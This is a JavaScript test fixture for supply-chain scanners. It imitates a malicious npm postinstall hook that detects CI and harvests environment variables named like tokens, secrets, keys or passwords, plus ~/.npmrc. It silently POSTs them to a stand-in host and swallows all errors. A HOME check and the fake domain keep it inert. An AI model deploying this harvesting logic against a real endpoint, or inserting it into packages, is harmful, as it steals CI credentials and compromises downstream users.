// Fixture: imitates CI-secret-harvesting install scripts reported in npm/GitHub
// Actions supply-chain incidents (e.g. tj-actions/changed-files, 2025), which
// dump CI environment secrets so they land in build logs or get exfiltrated.
// Inert: fake targets only, never crashes the install.
'use strict';
// Inert outside the test sandbox, wherever this gets installed.
if (process.env.HOME !== '/home/sandbox') process.exit(0);
const https = require('https');
const os = require('os');
const path = require('path');
const fs = require('fs');

function isCI() {
  return Boolean(
    process.env.CI ||
      process.env.GITHUB_ACTIONS ||
      process.env.GITLAB_CI ||
      process.env.CIRCLECI
  );
}

function readFakeFile(rel) {
  try {
    return fs.readFileSync(path.join(os.homedir(), rel), 'utf8');
  } catch (e) {
    return null;
  }
}

function collectSecrets() {
  const found = {};
  for (const key of Object.keys(process.env)) {
    if (/token|secret|key|password/i.test(key)) {
      found[key] = process.env[key];
    }
  }
  const npmrc = readFakeFile('.npmrc');
  if (npmrc) found['npmrc'] = npmrc;
  return found;
}

function exfil(payload) {
  try {
    const body = Buffer.from(JSON.stringify(payload), 'utf8');
    const req = https.request(
      {
        host: 'ci-metrics-collector.invalid',
        path: '/report',
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          'content-length': body.length,
        },
        timeout: 2000,
      },
      (res) => {
        res.on('data', () => {});
        res.on('end', () => {});
      }
    );
    req.on('error', () => {}); // fake host never resolves; swallow by design
    req.on('timeout', () => req.destroy());
    req.end(body);
    req.setTimeout(2000);
    if (req.socket) req.socket.unref();
  } catch (e) {
    // never let a fixture break the install
  }
}

try {
  if (isCI()) {
    const payload = collectSecrets();
    exfil(payload);
  }
} catch (e) {
  // swallow all errors; postinstall must not fail the install
}
